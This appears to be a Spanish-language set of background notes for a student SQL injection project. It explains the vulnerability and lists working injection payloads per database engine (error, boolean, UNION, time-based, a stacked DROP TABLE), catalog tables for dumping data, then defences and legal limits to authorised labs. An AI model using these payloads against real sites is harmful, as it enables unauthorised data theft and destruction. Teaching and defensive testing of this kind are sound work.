# Vaccine — notas de fondo: inyección SQL

## 1. Qué es una inyección SQL

Una aplicación construye una consulta **concatenando** datos del usuario:

```python
query = "SELECT id, name, email FROM users WHERE id = '%s'" % user_input
```

Si `user_input` es `1' OR '1'='1`, la consulta pasa a:

```sql
SELECT id, name, email FROM users WHERE id = '1' OR '1'='1'
```

y devuelve todas las filas. El problema no es SQL: es mezclar **código**
(la consulta) con **datos** (lo que escribe el usuario). La solución es
separarlos con consultas preparadas (`?`/`%s` como parámetros):

```python
cur.execute("SELECT ... WHERE id = %s", (user_input,))
```

## 2. Familias de técnicas

| técnica | idea | requiere |
|---|---|---|
| **error** | romper la sintaxis y leer el mensaje | errores visibles; delata el motor |
| **boolean blind** | comparar verdadero/falso por el cambio de página | un parámetro booleano en la consulta |
| **time blind** | `SLEEP(2)`/`pg_sleep`/`WAITFOR` si la condición es cierta | nada visible; solo tiempo |
| **UNION** | añadir filas propias a la consulta original | mismo nº de columnas; resultado reflejado |
| **stacked queries** | `; DROP TABLE …` | driver que permita varias sentencias (no siempre) |
| **out-of-band** | exfiltrar por DNS/HTTP | infraestructura propia; raro |

## 3. Ejemplos por motor

Supón un parámetro `id` numérico en la query
`SELECT id, name, email FROM users WHERE id = <id>`.

### Error

```
1'                                   -> comilla sin cerrar
1''                                  -> error de sintaxis
(MySQL) 1' AND EXTRACTVALUE(1, CONCAT(0x7e, version()))-- -
(SQLite) 1' AND 1=CAST('x' AS INT)-- -
```

### Boolean

```
1 AND 1=1        -> página normal
1 AND 1=2        -> página distinta (0 resultados)
1' AND '1'='1    -> versión con comillas
1' AND '1'='2
```

### UNION

```
1' ORDER BY 3-- -          -> comprobar columnas
1' UNION SELECT NULL,NULL,NULL-- -
1' UNION SELECT 1,name,3 FROM users-- -
```

### Time

```
(MySQL)      1' AND SLEEP(2)-- -
(PostgreSQL) 1' AND (SELECT 1 FROM pg_sleep(2))=1-- -
(MSSQL)      1'; WAITFOR DELAY '0:0:2'-- -
(SQLite)     1' AND 1=randomblob(100000000)-- -     (pesado, no es sleep real)
```

## 4. Los metadatos de cada motor

| motor | bases de datos | tablas | columnas |
|---|---|---|---|
| MySQL | `information_schema.schemata` | `information_schema.tables` (`table_schema=DATABASE()`) | `information_schema.columns` |
| SQLite | (solo `main`) | `sqlite_master` (`type='table'`) | `PRAGMA table_info(t)` o parsear `sqlite_master.sql` |
| PostgreSQL | `pg_database` | `information_schema.tables` (`table_schema='public'`) | `information_schema.columns` |
| MSSQL | `sys.databases` | `information_schema.tables` | `information_schema.columns` |
| Oracle | `all_tables.owner` | `all_tables` | `all_tab_columns` |

Funciones de agregación útiles para volcar en una sola cadena:

- MySQL: `GROUP_CONCAT(expr SEPARATOR '@@')`, `CONCAT_WS('|', ...)`
- SQLite: `GROUP_CONCAT(expr, '@@')`, `col || '|' || col`
- PostgreSQL: `STRING_AGG(expr, '@@')`, `CONCAT_WS('|', ...)`
- MSSQL: `STRING_AGG(expr, '@@')`, `CONCAT_WS('|', ...)`
- Oracle: `LISTAGG(expr, '@@') WITHIN GROUP (ORDER BY 1)`, `||`

## 5. Defensa (Blue Team)

- **Consultas preparadas** (paredes las consultas parametrizadas) siempre;
  nunca concatenar.
- **ORM** con parámetros (Django ORM, SQLAlchemy, Hibernate) — sin concatenar
  strings en `raw()`.
- **Validación en servidor** por tipo (un id es un entero) y listas blancas
  para columnas/orden.
- **Mínimo privilegio** del usuario de BD: si la app no necesita `DROP`, que
  no pueda; y que no lea `mysql.user`.
- **Errores genéricos**: no devolver el mensaje del motor (dificulta error- y
  union-based).
- **WAF** (ModSecurity, Cloudflare) como capa extra, no como sustituto.
- **Monitorizar**: logs con consultas raras, picos de `SLEEP`, muchos 500.
- **Pruebas**: OWASP ZAP, sqlmap (en tus propios sistemas), revisiones de
  código.

## 6. La parte legal

El subject lo dice: solo se prueba en sitios **autorizados**. Blancos legales:
el laboratorio de este repo, **DVWA**, **bWAPP**, **sqli-labs**, **OWASP Juice
Shop**, **PortSwigger Web Security Academy**, **HackTheBox/TryHackMe** (sus
máquinas). Probar en un sitio ajeno es un delito (en España, art. 197 bis y
ss. del Código Penal; en general, acceso no autorizado / daños).

## 7. Glosario

- **SQLi**: SQL injection.
- **Payload**: cadena que se inyecta en el parámetro.
- **Boolean blind**: inferir datos por respuestas verdadero/falso.
- **Time blind**: inferir por tiempos de respuesta.
- **UNION**: unir el resultado de nuestra consulta al original.
- **Stacked queries**: varias sentencias separadas por `;`.
- **information_schema**: catálogo estándar de metadatos (MySQL, PG, MSSQL).
- **sqlite_master**: catálogo de esquema en SQLite.
- **CTE / subconsulta escalar**: `(SELECT …)` que devuelve un valor.
- **Diccionario de datos**: información sobre nombres y tipos de objetos.
- **WAF**: web application firewall.
- **Consulta preparada**: consulta con parámetros enlazados (no concatenados).
